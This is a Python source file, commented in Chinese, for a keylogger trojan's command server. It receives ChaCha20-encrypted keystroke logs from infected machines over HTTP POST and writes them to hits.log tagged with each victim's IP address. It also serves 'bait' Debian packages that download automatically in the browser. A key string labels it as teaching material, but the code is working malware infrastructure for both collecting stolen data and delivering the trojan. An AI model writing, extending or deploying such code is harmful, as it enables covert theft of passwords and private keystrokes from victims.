#!/usr/bin/env python3
"""接收端：聽 HTTP POST /log，把每台被監聽機器回傳的鍵盤記錄寫進 hits.log。
用法: python3 server.py [port] [--psk 密鑰]   （預設 8765；密鑰須與木馬端一致）
"""
import hashlib
import struct
import sys
import os
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = 8765
PSK = "keylogger-trojan-teaching-psk"
_args = sys.argv[1:]
if "--psk" in _args:
    _i = _args.index("--psk")
    PSK = _args[_i + 1]
    del _args[_i:_i + 2]
if _args:
    PORT = int(_args[0])
OUT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "deliver", "out")
MAGIC = b"CCH\x01"

# 與 keylogger.py 同一份 ChaCha20（RFC 8439 §2.4）：偵測 CCH 前綴解密，
# 無前綴的舊版/明文 payload 原樣放行
def _rotl(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF

def _chacha_keystream(key, nonce, nbytes):
    head = ([0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
            + list(struct.unpack("<8I", key)))
    nwords = list(struct.unpack("<3I", nonce))
    out = bytearray()
    ctr = 1
    while len(out) < nbytes:
        init = head + [ctr & 0xFFFFFFFF] + nwords
        x = list(init)
        for _ in range(10):
            for a, b, c, d in ((0,4,8,12),(1,5,9,13),(2,6,10,14),(3,7,11,15),
                               (0,5,10,15),(1,6,11,12),(2,7,8,13),(3,4,9,14)):
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 16)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 12)
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 8)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 7)
        out += struct.pack("<16I", *[(x[i] + init[i]) & 0xFFFFFFFF for i in range(16)])
        ctr += 1
    return bytes(out[:nbytes])

def decrypt_payload(raw, psk):
    if not raw.startswith(MAGIC):
        return raw
    nonce = raw[len(MAGIC):len(MAGIC) + 12]
    ct = raw[len(MAGIC) + 12:]
    key = hashlib.sha256(psk.encode()).digest()
    ks = _chacha_keystream(key, nonce, len(ct))
    return bytes(a ^ b for a, b in zip(ct, ks))

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        """誘餌下載路由：/get/<檔名> 從 deliver/out/ 送檔，
        Content-Disposition 讓瀏覽器一點就自動存檔。"""
        if not self.path.startswith("/get/"):
            self.send_response(404)
            self.end_headers()
            return
        name = os.path.basename(self.path[len("/get/"):].split("?")[0])
        fp = os.path.join(OUT_DIR, name)
        if not name or not os.path.isfile(fp):
            self.send_response(404)
            self.end_headers()
            return
        data = open(fp, "rb").read()
        self.send_response(200)
        self.send_header("Content-Type", "application/vnd.debian.binary-package")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", f'attachment; filename="{name}"')
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        if self.path != "/log":
            self.send_response(404)
            self.end_headers()
            return
        n = int(self.headers.get("Content-Length", 0))
        body = decrypt_payload(self.rfile.read(n), PSK).decode(errors="replace")
        with open("hits.log", "a") as f:
            for line in body.splitlines():
                f.write(f"{self.client_address[0]} | {line}\n")
        print(f"<< {self.client_address[0]} {len(body)}B")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, format, *a):
        pass

if __name__ == "__main__":
    print(f"listening on :{PORT}")
    HTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
